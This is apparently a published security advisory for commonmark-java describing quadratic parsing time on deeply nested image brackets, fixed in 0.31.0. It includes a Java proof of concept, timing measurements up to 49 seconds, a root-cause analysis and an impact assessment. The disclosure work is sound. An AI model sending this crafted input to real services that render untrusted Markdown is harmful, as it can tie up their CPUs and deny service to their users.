---
title: Nested image brackets parse in quadratic time
summary: About 1 MB of nested image brackets keeps commonmark-java's parser busy for 49 seconds, so a few requests can tie up a server's CPU.
ghsa: GHSA-g3cr-8x4q-74q3
repo: commonmark/commonmark-java
severity: medium
cwes: [CWE-407]
ecosystem: maven
packages:
  - { name: 'org.commonmark:commonmark', affected: '<= 0.30.0', patched: 0.31.0 }
fixes:
  - https://github.com/commonmark/commonmark-java/commit/db9a54905e4d3daf8ad567084c504b859442c3b3
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: robinst, role: coordinator }
  - { login: robinst, role: remediation_developer }
timeline:
  - { date: 2026-09-23, event: reported }
  - { date: 2026-10-22, event: triaged }
  - { date: 2026-10-22, event: patched }
  - { date: 2026-10-22, event: released, note: 0.31.0 }
  - { date: 2026-10-22, event: published }
links:
  - { label: 0.31.0 release notes, url: 'https://github.com/commonmark/commonmark-java/releases/tag/commonmark-parent-0.31.0' }
---

## Summary

Parsing Markdown that nests image brackets - `![![![...x](u)](u)...` - takes time that grows with the square of the input length. A ~480 KB document blocks the parsing thread for about 13 seconds, and it gets worse fast: ~960 KB is ~49 seconds. `Parser.parse` is the one documented entry point and the Markdown going into it is usually untrusted, so a single request can tie up a CPU core.

## Proof of concept

```java
import org.commonmark.parser.Parser;

public class Poc {
    public static void main(String[] args) {
        int n = 80_000;
        String md = "![".repeat(n) + "x" + "](u)".repeat(n); // ~480 KB
        long start = System.nanoTime();
        Parser.builder().build().parse(md);
        System.out.println((System.nanoTime() - start) / 1_000_000 + " ms");
    }
}
```

One cold parse each against `org.commonmark:commonmark:0.30.0`, default `Parser.builder().build()`:

```text
~120 KB (n=20k)  ->   1.6 s
~240 KB (n=40k)  ->   3.9 s
~480 KB (n=80k)  ->  13   s
~960 KB (n=160k) ->  49   s
```

Roughly 4x the time for 2x the input, so it's quadratic. The same input with `[` instead of `![` (links, not images) parses in linear time.

## Cause

Every closing `](...)` runs the full close-bracket path, which copies the opener's content span in `InlineParserImpl.parseLinkInfo` via `scanner.getSource(opener.contentPosition, beforeClose).getContent()`. Links stay linear because forming one link disallows every enclosing opener ("no link inside a link", `disallowPreviousLinks`). Images have no such rule, since an image can contain images, so all N openers stay live and the N closers each copy a span that grows up to the whole input.

`maxInlineNesting` (default 100) bounds how deep the tree gets, which is what stopped the old `StackOverflowError`, but it doesn't cut the number of close-bracket passes or the copying, so the time stays quadratic. The sibling cases fixed in the same release (emphasis, backticks, stray `<`) each got a runtime fix. Nested images only got the depth cap.

## Impact

A thread parsing attacker-supplied Markdown is stuck for time quadratic in the input size. Any service rendering untrusted Markdown with commonmark-java that doesn't cap input length tightly is exposed - a few ~1 MB inputs will saturate the CPU. Availability only, no memory unsafety or data exposure. Verified against 0.30.0 (latest).
